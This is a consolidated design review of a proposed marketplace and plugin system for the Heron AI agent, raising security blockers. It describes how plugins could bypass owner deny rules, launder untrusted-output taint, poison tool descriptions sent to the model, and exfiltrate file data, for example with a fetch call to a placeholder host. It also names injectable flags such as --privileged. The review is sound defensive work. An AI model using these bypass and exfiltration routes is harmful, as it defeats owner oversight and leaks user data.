# Goldfish Review Report (consolidated)

**Target:** `docs/designs/heron-marketplaces-and-plugins.md` (FeatureRange L1-408, DetailedRange L409-end, boundary `## Detailed Implementation Plan`)
**Context given to reviewers:** `docs/designs/heron-model-hub.md` (umbrella, row X1), `docs/connector-platform.md`, `docs/designs/heron-v1-features.md`, `src/{mcp,connectors,skills,hermes,config,server,permissions}.rs`
**Reviewers (one instance each, fresh context):**

| Lens | Persona | Standard | Range |
|---|---|---|---|
| `zoom-out` | zoom_out.md | zoom-out-standard.md | whole file |
| `comprehension` | comprehension.md | re-implementation-standard.md | both ranges |
| `design` | design_critic.md | feature-spec-standard.md | L1-408 |
| `structural` | structural.md | feature-spec-standard.md | L1-408 |
| `impl-readiness` | implementation_readiness.md | implementation-readiness-standard.md | L409-end |
| `codebase` | codebase_details.md | implementation-readiness-standard.md | L409-end (+ code claims in L1-408) |

**Severity counts after deduplication:** 🔴 4 Blockers · 🟡 26 Majors · 🟢 22 Nits

**Overall verdict:** Not ready to approve. The MCP half (M1-M3, M8, M9) fits existing code well and is close. The plugin half has three security defects that make PLG-2/PLG-4 and the DOC amendment wording ("every one of them is checked like any other action", L452) untrue as designed, plus a missing script ABI. On X1, every lens that judged it found the "in-process QuickJS behind a host API, native code as Alternative B" framing honest (L20, OQ1 L76, Alt B L351-361, R1 L391). It is not yet the *narrowest safe* version because of `callTool`'s reach and decision identity (B1, M2), silent clean-run egress (M3), and taint timing (B3). The owner's choice is not re-opened here.

Synthesizer spot-check: `src/permissions.rs:472` (`let key = format!("{tool}:{summary}")`) and target L271/L439 (`tool: "plugin:<id>:<function>"`) confirmed, so B1 is verified against code.

---

## Prioritized Findings

### 🔴 B1. `heron.callTool` is decided under a synthetic tool name, so owner deny/ask rules and "switched off" settings are bypassed - Severity: Blocker
* **Reviewer Lens:** `zoom-out`, `comprehension`, `design`, `impl-readiness`, `codebase` (5/6); `structural` #11 (double-decide ambiguity)
* **Affected Scope:** L260, L268-272, L432-442 (pseudocode), L452; PLG-2 (L333)
* **Discrepancy Description:** `host_decide` calls `policy.decide(Call{tool: "plugin:<id>:<fn>", …})`. Deny, ask and allow rules match on `"{tool}:{summary}"` (`src/permissions.rs:472`, `:478`, `:493`, `:532`); the "switched this ability off" rule is `{tool}:*` (`:479`); the computer-use taint rule keys on tool name (`:511`). An owner rule `shell:*` (deny) never matches `plugin:notes:callTool:…`, so a plugin declaring ProcessExec with `uses_tools=["shell"]` runs a tool the owner turned off. `read_target` is dropped (L439), so folder grants and OutsideRead behave differently from the normal path; `summary` is undefined. L260 says the inner call runs "through the normal tool path", which would be a second decide (two Asks, two audit rows) — the doc does not say which. Also two different `host_decide` signatures (L268 vs L435-436), and L270 omits the `uses_tools`/`NEVER_CALLABLE` pre-filter the pseudocode has (`comprehension` #7).
* **Rationale & Recommendation:** For `callTool`, decide with the inner tool's real name, `summary(args)`, `risk(args)` and `read_target(args, ctx)`, and never looser than a plugin-level decision; `host_decide` keeps only the `uses_tools`/`NEVER_CALLABLE` and declared-class pre-filters. Put the plugin id in the audit row, not in `Call.tool`. One signature, one ordered rule list, one decision of record, one Ask card. Add invariant + weakened twin: "deny rule `X:*` denies `heron.callTool("X", …)` in every mode". Fix L452 wording.

### 🔴 B2. A host call that returns Ask has no mechanism to reach the owner - Severity: Blocker
* **Reviewer Lens:** `impl-readiness` (B1), `codebase` (B1), `comprehension` (#1), `zoom-out` (#3), `design` (#4), `structural` (#10)
* **Affected Scope:** L116-118 (CUJ 7), L251, L253, L268-276, L421, L435-441; M4, M7, M10
* **Discrepancy Description:** `Tool::call(&self, args, ctx)` (`src/tools/mod.rs:124`) receives only `ToolCtx` (`:21-31`: no Policy, approver or registry). All Ask handling, conversation grants (`agent.rs:958`), approver (`:943`, `:962`), journal gate/`journal::guarded` (`:915`, `:1020`) and egress ledger (`note_network`, `:880-889`) live in private `Agent::execute_call` (`:894-1070`). The pseudocode just `return v`. Undefined: who raises the card and its text; whether the JS thread blocks on `spawn_blocking`; what JS sees on Deny/decline; how a hook's "parked in the inbox" Ask resumes a fresh, discarded context (parked daemon actions are replayed from stored args, `permissions.rs:592-594`, a half-run script cannot be). L251 "excluding approval waits" cannot hold: the agent already wraps `tool.call` in `tokio::time::timeout`/`journal::guarded` (`agent.rs:999`, `:1020`, `:1029`). The shortcut `ctx.store.live_policy()` is the uncapped desktop policy, which would skip the channel ceiling (`App::channel_policy`, `app.rs:1264-1269`). Remote approval via Telegram (`telegram::remote_approvable`) and grant persistence for plugin Asks are unspecified.
* **Rationale & Recommendation:** Pick and specify one: (a) inject a per-run `HostBridge` (`decide`, `approve`, `call_tool`) built by M10 from the running Agent's capped Policy and Approver, with exact signature; or (b) treat Ask inside a host call as Deny ("needs approval"), as `mcp::serve_with` already does (`src/mcp.rs:309`), and for hooks park a re-run of the whole hook, not the host call. State whether mutating host calls go through `journal::guarded`, where `note_network` is called, remote-approval eligibility, grant keying, max wait, and how errors reach JS. Add it to M7/M10 checks.

### 🔴 B3. Taint timing is undefined and `callTool` output / trusted plugins launder taint - Severity: Blocker
* **Reviewer Lens:** `impl-readiness` (B3), `codebase` (B3), `design` (#3), `zoom-out` (#2), `comprehension` (#5)
* **Affected Scope:** L77 (OQ2), L240, L259-261, L274, L321 (T13), L335 (PLG-4)
* **Discrepancy Description:** Only `heron.fetch` "always taints". `callTool("web_fetch" | "web_search" | mcp__…)` returns untrusted output (`src/tools/web.rs:205`, `:217`) but nothing sets `ctx.tainted`; with OQ2 "trusted plugin" that text enters the conversation clean. It is unspecified whether taint applies immediately, so `fetch` then `kv.set`/`callTool("write_file")`/second `fetch` in one call is decided clean (PLG-2 tests decide with fixed taint, so it won't catch this). The agent decides output taint and `wrap_untrusted` from a fixed per-tool `untrusted_output()` (`agent.rs:1044-1060`), so a `PluginTool` cannot taint some calls and not others; `untrusted_errors` (default false, `tools/mod.rs:116`) is never set for plugin exception text. Kv taint-bit encoding and the `tainted:{sid}` session for hook runs are undefined.
* **Rationale & Recommendation:** Every host call uses the parent run's `ToolCtx.tainted` (same Arc); `fetch`, any untrusted-output inner tool, and `kv.get` of a tainted value set it before returning to JS, trusted or not. State the exact mechanism (PluginTool sets flag + kv and wraps with `util::wrap_untrusted`, or a per-call hook in `execute_call`) and `untrusted_errors() == !trusted`. Define kv taint encoding. Extend PLG-4 with "fetch then kv.set in one call Asks in Auto and Yolo" and a weakened twin. Consider deferring OQ2.

### 🔴 B4. The script ABI (entry, arguments, returns, host-function shapes) is missing - Severity: Blocker
* **Reviewer Lens:** `comprehension` (#2); supported by `codebase` (Context::base intrinsics)
* **Affected Scope:** L216-219, L240, L250, L253, L257-264
* **Discrepancy Description:** "The plugin's script is evaluated, then the named tool or hook function is called" (L240) does not say how functions are exposed (global? exported object? `loader` is banned so not ES modules), how `args` are marshalled or validated against `parameters`, what return types become tool output, what hooks receive/return, whether host functions are sync or Promise-returning, or each host function's return shape (`fetch` → string? status? cap?; `kv.get` miss → null/undefined?). `codebase` notes `Context::base` in rquickjs omits JSON/Promise/RegExp (unverified against 0.15.0), so the intrinsic set is itself an open decision.
* **Rationale & Recommendation:** Add a "Script ABI" subsection: names, signatures, value conversions, intrinsic set (e.g. `Context::custom` with JSON), error mapping. Plugin authors and the M7 implementer both need it; without it M7 is a design task, not a build task.

---

### 🟡 M1. Plugin tool descriptions, schemas and error text reach the model, outside G7 - Severity: Major
* **Reviewer Lens:** all six
* **Affected Scope:** G7 L58, Non-Goals L65, L91/L183 (MCP probe descriptions), L112, L218, L233, L274, T1
* **Discrepancy Description:** `ToolRegistry::schemas()` sends every tool's description and parameters on every turn (`tools/mod.rs:208-213`), unwrapped and untainted. Manifest `tools[].description` is bundle text placed in every run, including clean ones (classic tool poisoning). The enable sheet shows only classes and tool names. MCP clips to 600 chars and prefixes `[MCP:name]` (`mcp.rs:226`); the plugin path says nothing. T1 claims "no route feeds it to a prompt" with no invariant.
* **Rationale & Recommendation:** Show each tool's full description and schema verbatim at enable; state in G7 that enabling accepts that text; cap and prefix like MCP; `untrusted_errors = !trusted`. Add a threat row and an invariant that no prompt builder reads `market::`/`plugins::` caches.

### 🟡 M2. `callTool` reaches nearly the whole tool registry; the "six-function, no file/socket/process" claim misleads - Severity: Major
* **Reviewer Lens:** `design` (#7), `comprehension` (#6), `zoom-out` (#15), `impl-readiness` (M-g)
* **Affected Scope:** L20, L68, L222, L260, L437 (`NEVER_CALLABLE`), L452
* **Discrepancy Description:** Declaring ProcessExec + `uses_tools=["shell"]` gives command execution (clean ProcessExec is Allow in Auto, `permissions.rs:554`). `remember` (LocalStateWrite) lets a plugin plant persistent memory text that later reaches models with no taint. `computer_*`, Telegram sends, MCP tools reachable. `NEVER_CALLABLE` is a deny-list naming only `delegate` and not-yet-existing C3 bot-call tools; `plugin__*` (including self) are callable, giving unbounded recursion with 16 host calls and a blocking thread per level. `uses_tools` namespace undefined.
* **Rationale & Recommendation:** Use an allow-list of callable tools; exclude `computer_*`, memory writes, messaging, schedule and all `plugin__*` in v1 (or Ask on every callTool). Define `NEVER_CALLABLE` literally and the `uses_tools` namespace. Add a reach table (token, Keychain, taint flag, approval routes, fs, net, process) and reword L20/L68/L452.

### 🟡 M3. Clean-run exfiltration: LocalRead + NetworkEgress are allowed silently; no threat row - Severity: Major
* **Reviewer Lens:** `design` (#2), `structural` (#4)
* **Affected Scope:** L111 (CUJ 6 declares exactly these), L259, L261, L271, T12 L320, T13 L321, L307-324
* **Discrepancy Description:** `permissions.rs:516-517` (LocalRead Allow) and `:549` (clean NetworkRead/Egress Allow in every mode). A plugin can `callTool("read_file", …)` or `kv.get`, then `fetch("https://x/?d="+data)`, no prompt, even in Ask mode once the outer call is approved. The doc never says whether NetworkEgress counts as "sending" under `:505`.
* **Rationale & Recommendation:** Add a T-row; pick and record one control (fetch Asks after any read in the same call; fetch limited to manifest hosts shown at enable; or separate warning for read + egress) with an invariant; add NetworkEgress to PLG-2's sweep.

### 🟡 M4. Runtime limits cannot stop a runaway script as written, and the limit terms contradict - Severity: Major
* **Reviewer Lens:** `design` (#5), `comprehension` (#8), `structural` (#12), `impl-readiness` (N4, N6), `codebase` (N-12)
* **Affected Scope:** G6 L57, L244-253, PLG-12 L343, M7 L479
* **Discrepancy Description:** `tokio::time::timeout` around `spawn_blocking` does not cancel the thread; only the interrupt handler can, and native built-ins (large sort, JSON near heap cap, `repeat`, regex backtracking) may run long between checks. Pending-job draining (`execute_pending_job`) and microtask floods are not addressed. G6/PLG-12 say "instruction budget" but the table has a 200 ms clock (QuickJS has no instruction counting). Undefined: behaviour at 16 host calls, what the 64 KB output measures, where/how the "three stops an hour" counter is kept (`plugin_engine` has no Store).
* **Rationale & Recommendation:** Wall timeout sets an atomic flag read by the interrupt handler; specify job-queue draining and caps; one budget table with on-exceed behaviour and counter persistence; rename the test (e.g. `…_at_script_time_budget`); add ReDoS and microtask-flood cases to PLG-12; M7 proves `set_interrupt_handler` fires during regex/sort.

### 🟡 M5. A QuickJS crash/abort kills all of Heron; no risk entry - Severity: Major
* **Reviewer Lens:** `design` (#6)
* **Affected Scope:** R1 L391, risk table L389-399, threat table L307-324
* **Discrepancy Description:** R1 covers only memory-corruption-to-code-execution. QuickJS `assert`/`abort`, native stack overflow, or a Rust panic crossing FFI would kill the server, daemon and pending approvals; a startup hook could crash-loop Heron.
* **Rationale & Recommendation:** Add a risk row; write "plugin X running" before each call and auto-disable on next start after a crash; count crashes per plugin; keep native stack limit well below the blocking-thread stack.

### 🟡 M6. npm/PyPI "package pin" checks registry metadata, not the bytes run; hourly recheck breaks the privacy NFR; shared caches allow poisoning - Severity: Major
* **Reviewer Lens:** `zoom-out` (#6), `structural` (#5), `comprehension` (#10, #11), `design` (#9), `impl-readiness` (M-c), `codebase` (N-6)
* **Affected Scope:** G3 L54, CUJ 5 L104-107, L168-176, L182, L196, OQ4, OQ5 L80, NFR L403, T5, PLG-8, L425 (`package_pin: Option<String>`)
* **Discrepancy Description:** `observed` = registry `dist.integrity`, never compared to what `npx`/`uvx` fetch or run from cache; published versions are already immutable, so the recheck detects only registry compromise. Hourly recheck at server start contacts npm/PyPI automatically, contradicting "contacted only on the owner's action" (L403). Which PyPI artifact is pinned is undefined; OCI "digest resolvable" has no defined registry client/auth. Pin string grammar, cache key and fetch owner undefined. Writable shared `~/.npm`/uv caches let one sandboxed server tamper with another's (and the owner's unsandboxed `npx`); `~/.npmrc` (registry override, `_authToken`) is read.
* **Rationale & Recommendation:** Either label honestly (exact version + recorded integrity, no periodic recheck, drop CUJ 5's npm path, narrow G3/T5/PLG-8), or make it real (install once into a per-server folder with `--ignore-scripts`, verify tarball hash, run local bin). Per-server `npm_config_cache`/`UV_CACHE_DIR`; deny owner caches and `.npmrc`/`pip.conf`; define pin grammar per kind. Add an Alternative for this choice (see M24).

### 🟡 M7. OCI installs: seatbelt does not confine the container, secrets never reach it, and the reach statement is false - Severity: Major
* **Reviewer Lens:** all six
* **Affected Scope:** CUJ 2 L90 ("Heron's own ports: no"), L172, L190-199, T6, PLG-10
* **Discrepancy Description:** Seatbelt wraps only the `docker` CLI; the container runs in Docker's VM and can reach host ports via `host.docker.internal`; the CLI needs the root-equivalent Docker socket; `docker run -i --rm img@digest` passes no `-e` flags, so env/secret_env never arrive.
* **Rationale & Recommendation:** Drop OCI from v1 installs (like remote servers), or generate `-e NAME` args, state "isolated by Docker, not seatbelt; Heron's ports reachable", and exclude OCI from PLG-10's implied coverage.

### 🟡 M8. Registry fields go into argv unvalidated; registry runtime/package arguments are ignored - Severity: Major
* **Reviewer Lens:** `design` (#10), `comprehension` (#12)
* **Affected Scope:** L156, L169-172
* **Discrepancy Description:** Publisher-written `identifier` such as `--call=…` or `--privileged` becomes an option to npx/uvx/docker. `runtimeArguments`, `packageArguments`, `runtimeHint`, env defaults are dropped (breaking many servers) or would need passthrough (allowing `-v /:/host`).
* **Rationale & Recommendation:** Validate identifiers per ecosystem grammar (no leading `-`, no whitespace), insert `--`, define argument handling (allow-list, or show and refuse dangerous flags).

### 🟡 M9. The MCP seatbelt profile is a weaker hand-built deny-list and contradicts existing sandbox constraints - Severity: Major
* **Reviewer Lens:** `codebase` (M-1, M-2, M-4), `design` (#11), `structural` (#8), `comprehension` (#18), `impl-readiness` (M-e)
* **Affected Scope:** L190-199, L420, L426, T6 L314, PLG-10
* **Discrepancy Description:** (a) Ports: MCP children start in `App::assemble` (`app.rs:789-811`) before the native endpoint binds `127.0.0.1:0` (`server.rs:330-333`), so `bound_ports()` is empty at profile build; `deny_local_ports` (`tools/shell.rs:232`) omitted. (b) Denying Keychain mach services contradicts `sandbox.rs:128-131`/`:529-530` (TLS root certs via securityd). (c) Existing profiles deny reads under home by default via `ReadRoots::refused_paths()` (`permissions.rs:1067-1121`, `sandbox.rs:465`, `:499`, `:523`); the doc's deny-list misses `~/.netrc`, `.npmrc`, `.pypirc`, `.docker/config.json`, `.config/gh`, `.kube`, browser profiles; no unix-socket denies (cf. `sandbox.rs:444-454`, `egress/mod.rs:124-131`); env secrets readable by same-user processes via `KERN_PROCARGS2`. (d) `own_config_dirs` takes one `CliSpec` (`sandbox.rs:364`); `sandbox::wrap` takes a `Profile` enum (`:550`) and honours `active(cfg)` (sandbox off, `HERON_SANDBOX`), while the doc uses `available()`; cache paths not literal; Linux Bubblewrap unaddressed.
* **Rationale & Recommendation:** Add `Profile::Mcp` in `sandbox.rs` reusing `refused_paths()`, `secrets()`, `ca_bundles()`, `local_sockets`; start MCP after the port is bound (or reserve it) and reuse `denied_ports`; decide the Keychain mach question explicitly with a test; literal path lists; define interaction with `active()` and the new `sandbox` field; list remaining readable credential files in T6's residual. Add an "allow-list profile" Alternative (M24).

### 🟡 M10. Install/enable classification conflicts with umbrella X1 ("desktop-only Privileged") - Severity: Major
* **Reviewer Lens:** `structural` (#1), `zoom-out` (#5), `codebase` (M-9)
* **Affected Scope:** L48, L278, R1 L391, R7/T3 L311, L397, L450; umbrella `heron-model-hub.md:23`
* **Discrepancy Description:** Umbrella says install/enable are "desktop-only Privileged actions" and implies only Alternative B needs an `ACCEPTED_RISKS.md` entry. This doc says they are "owner clicks, not approvals" (not through `Policy::decide`), any token holder (CLI) can call them, and R1 records an accepted risk for A. Routes rely on `auth`'s loopback check (`server.rs:154-178`), which only applies when `loopback_only` is set (`:166`); connector/credential changes additionally require `local_connector_admin` (`server.rs:1768-1775`, `connector-platform.md:28`). The owner approves X1 on the umbrella's wording.
* **Rationale & Recommendation:** Make the two docs say the same thing (including naming R1 in X1's "what remains given up"). Require `local_connector_admin` (or a shared helper) on every state-changing `/api/market/*` and `/api/plugins/*` route, especially secret-writing ones.

### 🟡 M11. Nonce/probe/install flow is self-contradictory; repin and catalog-review are not bound to what the owner saw - Severity: Major
* **Reviewer Lens:** `impl-readiness` (M-d), `codebase` (M-8), `structural` (#6), `design` (#21), `comprehension` (#17), `zoom-out` (#13)
* **Affected Scope:** L181-183, L287-291, L296, CUJ 2, T4, PLG-7/8
* **Discrepancy Description:** The nonce is single-use but both probe and install use it. Probe has no secret-values body though CUJ 2 pastes the token before "Start once". Where the probe fingerprint is held until install is unstated; install without a probe would be TOFU. `/repin` and `/catalogs/review` carry no expected hash, unlike `/enabled` (L296); if the new pin comes from the request body it is arbitrary.
* **Rationale & Recommendation:** `PlanBook::peek` for probe, consume on install; store probe fingerprint on the plan entry and refuse install without it; in-memory secrets in probe body; require the expected new pin/index hash in repin and catalog-review bodies, read the actual value from server state; extend PLG-7/8. Keep nonce+hash only if both are justified.

### 🟡 M12. Event hooks depend on non-existent events and surfaces, can loop, and are speculative - Severity: Major
* **Reviewer Lens:** `zoom-out` (#4), `comprehension` (#4, #9), `impl-readiness` (M-f), `codebase` (M-12)
* **Affected Scope:** L38, L219, L276, T15 L323, L328, L427
* **Discrepancy Description:** The bus publishes `{"type":"run_end"}` with no payload (`app.rs:1298`); no `run_finished` or `schedule_fired` exists; `agent::Event` (`agent.rs:19-29`) has none. `Surface` is test-only (`tests/security_invariants.rs:14-23`). The hook policy's construction is unnamed ("daemon job" undefined; daemon uses `daemon_mode`, `app.rs:1678`, not fixed Ask). A hook run emitting `run_finished` re-fires itself. No CUJ uses hooks, yet they pull in a new Surface, bus dispatch, unattended Asks (B2) and push owners toward OQ2 "trusted" (B3).
* **Rationale & Recommendation:** Preferred: cut hooks from v1 (plugin code runs only as tools in an owner run). Otherwise name the bus event types and payload sources, build the policy via `permissions::cap_mode` + `App::channel_policy`-style construction with `ParkingApprover` (`agent.rs:2617`), forbid hook runs from triggering hooks, and test that.

### 🟡 M13. Bundle hash definition is inconsistent and not canonical - Severity: Major
* **Reviewer Lens:** `zoom-out` (#10), `comprehension` (#15), `design` (#16), `impl-readiness` (M-i)
* **Affected Scope:** Definitions L34 vs §5 L224-225; M5 test `local_folder_packs_to_same_hash_as_bundle`
* **Discrepancy Description:** L34: sorted length-prefixed (path, bytes) pairs. L225: plus "the manifest's canonical TOML" — undefined, and a packed bundle carries the manifest as JSON. Integer width/endianness only implied via `mcp::fingerprint` (which is private, `mcp.rs:197`).
* **Rationale & Recommendation:** Treat `heron-plugin.toml` as an ordinary file in both forms and hash only sorted (path, bytes) tuples with stated width/endianness; no canonicalisation.

### 🟡 M14. Hermes reuse is misdescribed, and reused helpers are private and outside unit scopes - Severity: Major
* **Reviewer Lens:** `impl-readiness` (M-a), `codebase` (M-5, M-6, N-1, N-2), `comprehension` (#14), `design` (#17), `zoom-out` (#16)
* **Affected Scope:** CUJ 10 L131-132, L35, L159, L178, L225, L229-230, L422
* **Discrepancy Description:** `hermes::write_skill` is private (`hermes.rs:254`) and writes flat `<skills_dir>/<name>.md` (`:263`), not `<name>/SKILL.md`; names must pass private `skill_name_ok` (`:186-194`); bodies are clipped to 8,000 chars (`:17`, `:149-154`), conflicting with "full text shown". `hermes::Proposal` has only `{id, kind, title, body, status}` (`:20-28`) and lives in one kv key replaced per import (`:15`, `:62-66`); plugin proposals need hash, source, plugin id, "replaces" with both texts. Also private: `mcp_name_ok` (`server.rs:1745`), `mcp::fingerprint` (`mcp.rs:197`), `connectors::save` (`connectors.rs:195`). M2/M5 scopes exclude those files.
* **Rationale & Recommendation:** Name who widens visibility (pre-step or owning unit) and adjust scopes; fix the skill path to one layout; define `plugins::Proposal`, storage key, id scheme, multi-bundle merge, path-to-name derivation, overwrite/"replaces" behaviour, body cap.

### 🟡 M15. Work units: wrong dependencies, cross-scope signature changes, overlapping scopes, a check that always passes - Severity: Major
* **Reviewer Lens:** `zoom-out` (#11, #12), `impl-readiness` (M-b, M-n, M-o, N2), `comprehension` (#20, #26), `structural` (#24)
* **Affected Scope:** L22, L152, L231, R8 L398, Work units L473-486
* **Discrepancy Description:** M8 "depends on G1" (G1 is a Goal here, L52; if umbrella unit, say so and why). M10 hard-depends on C3.B5 though L231/R8 design for its absence. OQ1 gates M10 but not M6/M7, the units B/C would replace. M9 depends on unmerged E5 yet says it adds the env builder itself. Changing `McpClient::connect`/`attach` (`mcp.rs:32`) breaks `app.rs:798`, outside M9's `src/mcp.rs` scope, so M9's `cargo test --lib mcp::` fails to compile. M1-M3 share `src/market/**`, M4-M5 share `src/plugins/**`, M10 is `src/**`; M11 shares `tests/security_invariants.rs` with other child docs with no cross-doc ordering. One wiring unit (M10) for both halves contradicts L22's "MCP half can ship first". M6's check `(loader\|dyn-load\|full)` under `grep -E` matches the literal string if the backslash survives, so the negated grep always passes; it also checks only `-i rquickjs-core`.
* **Rationale & Recommendation:** Drop C3.B5 from M10; make E5 soft; resolve G1; move the OQ1 gate to M6/M7; split M10 into M10a (market/MCP) and M10b (plugins); give new `connect`/`attach_with` signatures or move the app.rs edit into M9's scope; narrow per-file scopes; serialise security_invariants.rs across docs; fix the M6 grep and also check `-i rquickjs`, failing if feature `std` does not exist.

### 🟡 M16. Live attach vs restart is undecided - Severity: Major
* **Reviewer Lens:** `impl-readiness` (M-m), `codebase` (M-7)
* **Affected Scope:** CUJ 2, CUJ 6, CUJ 9, L183, L233, L288, L296, L427
* **Discrepancy Description:** `ToolRegistry` is built once in `App::assemble` and frozen (`app.rs:780-825`); existing MCP routes reply "Restart Heron…" (`server.rs:1726`, `:1742`). "Install and turn on" and the enable toggle imply live effect. Config writes go through `App::save_config(ConfigChange, …)` (`app.rs:871`); no variant named.
* **Rationale & Recommendation:** Decide (restart or hot registration), reflect it in CUJs and route responses, name the `ConfigChange` variant.

### 🟡 M17. New persisted state lacks a single inventory and restore semantics - Severity: Major
* **Reviewer Lens:** `structural` (#17), `comprehension` (#16), `design` (#13), `codebase` (N-10, N-11), `impl-readiness` (N6)
* **Affected Scope:** L226, L228, L274, L425, L480; `KEPT_KV` `app.rs:517`
* **Discrepancy Description:** Only `plugin_pin:*`/`mcp_pin:*` are kept on restore. `plugin_on:*`, `plugins.trusted`, `plugin_catalog:*`, package pins, `mcp_env:*`, `mcp_off:*` follow the backup, so restoring an older copy can re-enable a disabled plugin or revert a pin. Undefined homes: pending changed-catalog index, package-pin recheck cache, three-strikes counter, `heron.log` file, custom-connector fields for a private URL (`connectors::validate` needs id/category/permission, `connectors.rs:114-164`).
* **Rationale & Recommendation:** One table of every new kv key/file/config field with value format and restore behaviour; `plugin_on:*` in STRICTER_KV.

### 🟡 M18. Route table lacks schemas and is missing routes - Severity: Major
* **Reviewer Lens:** `comprehension` (#13, #17), `impl-readiness` (M-l)
* **Affected Scope:** §7 L280-297, CUJ 1 L85, L162, L226
* **Discrepancy Description:** No request/response bodies, status codes or error strings. Missing: marketplace server uninstall (Keychain `mcp_env:*` and config never removed), plugin remove, catalog refresh, CUJ 9 "Review update" and its diff function. CUJ 1's card (title, version, description) doesn't fit `ConnectorCard` (`connectors.rs:37-47`), which "is reused as is".
* **Rationale & Recommendation:** Complete the table with schemas, nonce rules and the `GET /api/market` card mapping.

### 🟡 M19. `heron.notify` reaches Telegram silently and can imitate approval notices - Severity: Major
* **Reviewer Lens:** `codebase` (M-10), `design` (#14), `impl-readiness` (N12)
* **Affected Scope:** L263
* **Discrepancy Description:** `alerts::phone_batch` forwards new inbox rows to Telegram (`alerts.rs:309-321`); `notify` is LocalStateWrite, which is Allow when clean in Ask/Auto (`permissions.rs:553`), so plugin text goes to a third party without asking. Plugin text sits beside Heron's own "waiting for your approval" bodies (`app.rs:4595`, `:4667`). Whether any feature feeds inbox items to a model is unstated.
* **Rationale & Recommendation:** Reclassify as egress or mark plugin rows not-forwarded and never model-fed; fixed non-plugin prefix, `listing_text` sanitising, length cap, rate limit.

### 🟡 M20. G4 is unmet for existing servers, and a downgrade silently runs unsandboxed - Severity: Major
* **Reviewer Lens:** `structural` (#7), `comprehension` (#24)
* **Affected Scope:** G4 L55, L45, L179, OQ3 L78, L425
* **Discrepancy Description:** G4 says MCP secrets "live only in the Keychain", but only new installs move; existing `[mcp.servers].env` stays plaintext. An older build rewriting config drops `sandbox`, `secret_env`, `package_pin` so it "fails or runs unsandboxed", handled only by a CHANGELOG line. `source` semantics (free string, `plugin:<id>`) undefined.
* **Rationale & Recommendation:** Scope G4 or add a migration step + OQ; state the downgrade as an accepted risk or add a guard (kv marker checked on start); define `source` behaviour.

### 🟡 M21. "Every invariant has a weakened twin" is not met; threats lack invariants - Severity: Major
* **Reviewer Lens:** `structural` (#2, #15), `impl-readiness` (N8), `comprehension` (#27)
* **Affected Scope:** G8 L59, L328, L338, L342-345, M11 L483
* **Discrepancy Description:** Twins listed only for PLG-1,2,3,4,6,8,9,10; none for PLG-5,7,11,12. G8 puts all invariants in `tests/security_invariants.rs` but PLG-7/11/12 are lib tests. M11's check names one twin. T2, T9 (path traversal), T10, T15 cite no PLG or test.
* **Rationale & Recommendation:** Add twins or relax G8 with named exceptions; name each twin test in M11's check; give T9/T15 IDs or lib tests.

### 🟡 M22. No network test seam or fixtures for M1, M2, M5, M12 - Severity: Major
* **Reviewer Lens:** `impl-readiness` (M-j, M-k)
* **Affected Scope:** L414, L418, L429, L484
* **Discrepancy Description:** Registry URL is a constant; HTTPS-only and private-address refusal block a 127.0.0.1 fake; M1's "small trait" is unnamed; env-prefix checks are banned, so `local_web_fetch_allowed()` (`permissions.rs:1430`) cannot be the seam. The registry fixture is described only by shape and needs a live fetch; npm/PyPI metadata fixtures for M2 unlisted. Shared web client is 30 s / 3 MB (`web.rs:13`, `:58`), not the doc's 10 s / 2 MB.
* **Rationale & Recommendation:** Name the trait (e.g. `market::Http`), its production impl and limits, and how App/routes inject a fake; inline or pin fixtures.

### 🟡 M23. Script and binary are checked then re-read (TOCTOU) - Severity: Major
* **Reviewer Lens:** `design` (#12)
* **Affected Scope:** L174, L182, L234, L240
* **Discrepancy Description:** Hash is checked at startup/update, but it is unstated whether each call re-reads `bundle.json`; an unsandboxed legacy MCP server (OQ3) could swap it. Same gap between hashing and spawning a local binary.
* **Rationale & Recommendation:** Keep verified script bytes in memory; run a verified copy of binaries from Heron's per-server folder.

### 🟡 M24. Alternatives section omits the major MCP-side choices - Severity: Major
* **Reviewer Lens:** `structural` (#9)
* **Affected Scope:** L349-385
* **Discrepancy Description:** No documented alternatives for dependency pinning (per-server install + lockfile + `npm ci`, answering OQ4/R5), allow-list vs deny-list seatbelt profile (admitted weakness L199), or binding re-approval to the probe rather than registry metadata. Alternative A (chosen) has no entry though L76/L451 refer to it.
* **Rationale & Recommendation:** Add short Alternatives H and I and an "A (chosen)" pointer.

### 🟡 M25. M9 spawn behaviour leaves cases undefined - Severity: Major
* **Reviewer Lens:** `comprehension` (#25), `codebase` (N-5), `impl-readiness` (N9)
* **Affected Scope:** L426, R4 L394, CUJ 2
* **Discrepancy Description:** "Missing secret fails closed": no start, or start without the var? Status string location (`mcp_status`, `app.rs:789-811`)? Does `probe()` use in-memory plan secrets? Stderr is `Stdio::null()` (`mcp.rs:42`) and seatbelt denials go to the system log, so R4's "card shows sandbox denials from stderr" and CUJ 2's error text have no source. Inherited cwd lets `npx` pick up a local `node_modules`.
* **Rationale & Recommendation:** Specify each case; capture stderr (bounded) or drop the claim; set the child cwd.

### 🟡 M26. Host API is larger than needed (`fetch`, `log`) - Severity: Major (simplification)
* **Reviewer Lens:** `zoom-out` (#7), `structural`/`design`/`comprehension` (log effect class)
* **Affected Scope:** L257-264, OQ2, PLG-4
* **Discrepancy Description:** `heron.fetch` duplicates `callTool("web_fetch")` (which already has private-address refusal and ledger) and brings its own taint special case; `heron.log` is a second output channel with its own UI and is mis-classed `LocalRead` though it writes.
* **Rationale & Recommendation:** Keep `callTool`, `kv.get`, `kv.set`, `notify`; drop `fetch` and `log` (or class `log` as LocalStateWrite with a cap). Smaller PLG-1.

---

### 🟢 Nits

| # | Lens | Where | Issue → fix |
|---|---|---|---|
| N1 | codebase, impl-readiness, comprehension, design, zoom-out | L238-242, L423 | rquickjs 0.15.0, publish date, download count, feature `std`, "as far as we know" are unverified; `rquickjs` absent from Cargo.toml/lock. Make M6/M7 explicit pre-build checks that fail on missing feature/API or extra globals. |
| N2 | structural, zoom-out | X1 vs L361 | B's broken invariants listed differently (PLG-1..3 vs PLG-1,2,3,4,11,HUB-3). Align. |
| N3 | structural | L76 vs L454 | "Second" accepted risk vs "instead". Pick one. |
| N4 | structural | L276, OQ2 | Hook trust extends OQ2 beyond output taint; mention it in OQ2. |
| N5 | structural | L161 | `listing_text` not applied to catalog name/publisher/summary or manifest display fields. |
| N6 | structural | headings | Sentence vs title case mixed. |
| N7 | structural | L139, L205, L218 | Code blocks lack language tags; `parameters = { ... }` invalid TOML. |
| N8 | structural | L462 | Garbled sentence "or the limit code block merge"; FeatureRange lacks pointer to Verification Plan. |
| N9 | structural | L22 | Unit count under the B variant unstated. |
